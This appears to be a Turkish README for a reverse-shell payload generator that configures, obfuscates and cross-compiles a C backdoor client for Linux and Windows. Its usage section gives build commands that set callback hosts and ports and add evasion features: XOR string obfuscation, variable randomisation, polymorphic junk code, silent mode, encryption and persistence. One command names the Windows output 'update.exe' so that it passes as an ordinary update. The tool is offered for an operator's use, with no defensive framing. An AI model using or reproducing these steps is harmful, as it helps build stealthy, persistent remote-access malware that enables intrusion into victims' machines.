# 🛠️ Rric00 Payload Generator (Single-Source Builder)

Rric00 Ters Kabuk (Reverse Shell) için otomatik C kaynak kodu konfigürasyon,
gizleme (obfuscation) ve çapraz derleme (cross-compilation) aracıdır.

---

## 🏛️ Mimari: Tek Kaynak (Single Source of Truth)

Bu generator, C kodlarını ayrı klasörlere kopyalamaz (kod tekrarı / duplication yapmaz).
Doğrudan ana projedeki orijinal C kodlarını (`src/main_client.c`, `src/client/client.c`, `src/common/*.c`)
girdi olarak kullanır.

Operatörün belirlediği `LHOST`, `LPORT`, `SILENT_MODE`, `ENABLE_CRYPTO` gibi değerler, C önişlemcisine
(Preprocessor) `-D` bayrakları aracılığıyla derleme anında doğrudan enjekte edilir:
```bash
gcc -Wall -Wextra -Iinclude -O2 -s -DDEFAULT_HOST="192.168.1.50" -DDEFAULT_PORT=4444 -DSILENT_MODE ...
```

---

## 📁 Dizin Yapısı

```text
generator/
├── builder.py              # Ana giriş noktası ve CLI arayüzü
├── core/
│   ├── __init__.py         # Core alt paket tanımlayıcısı
│   ├── compiler.py         # gcc ve mingw derleme işlemleri (Single-Source)
│   ├── config_patcher.py   # -D makro bayrakları oluşturucu & girdi doğrulayıcı
│   └── obfuscator.py       # XOR dizgi gizleme ve C dizi üreteci
├── output/
│   └── .gitkeep            # Üretilen payload'ların konumu (gitignore korumalı)
├── requirements.txt        # Python bağımlılıkları (rich, colorama)
└── README.md               # Bu dokümantasyon
```

---

## 🚀 Kurulum

Python 3.8 veya üzeri gereklidir.

```bash
cd generator
pip install -r requirements.txt
```

### Sistem Derleme Araçları

- **Linux Hedef:** `gcc`, `strip`, `make`, `libssl-dev`, `zlib1g-dev`
- **Windows Hedef (MinGW Cross-Compile):**
  ```bash
  sudo apt install gcc-mingw-w64
  ```
  *Not: Windows cross-compilation için MinGW uyumlu OpenSSL (`libcrypto`) ve `zlib` kütüphanelerinin kurulu olması gerekir.*

---

## 💡 Kullanım Örnekleri

### 1. Komut Satırı (CLI) Modu

```bash
# Standart Linux sessiz mod (OPSEC) payload üretimi
python3 builder.py --lhost 192.168.1.50 --lport 4444 --os linux

# Değişken randomizasyonu ve polimorfik junk kod ile gizlenmiş Linux payload
python3 builder.py --lhost 10.0.0.5 --lport 4444 --os linux --randomize-vars --junk-code --junk-count 20

# Debug / Test amaçlı logları açık Linux payload üretimi
python3 builder.py --lhost 127.0.0.1 --lport 5099 --no-silent --crypto

# Windows için AES şifreli ve kalıcılık özellikli .exe üretimi
python3 builder.py --lhost 10.0.0.5 --lport 8080 --os windows --crypto --persistence --output output/update.exe

# Yardım menüsü ve tüm bayraklar
python3 builder.py --help
```

### 2. İnteraktif Menü Modu (Rich TUI & Wizard)

```bash
python3 builder.py --interactive
# veya
python3 builder.py -i
```

İnteraktif modda:
- 🎨 Çift kenarlıklı stilize ASCII afiş
- 📋 Menüden platform seçimi (Linux ELF / Windows EXE)
- 🧙 Adım adım girdi alma sihirbazı (LHOST, LPORT, Feature Flags)
- 📊 `rich.Table` ile derleme öncesi görsel yapılandırma özeti ve operatör onayı
- ⏳ 5 adımlı canlı ilerleme çubuğu (`rich.progress.Progress`)
- 🛡️ Değişken isim randomizasyonu ve junk code enjeksiyonu entegrasyonu
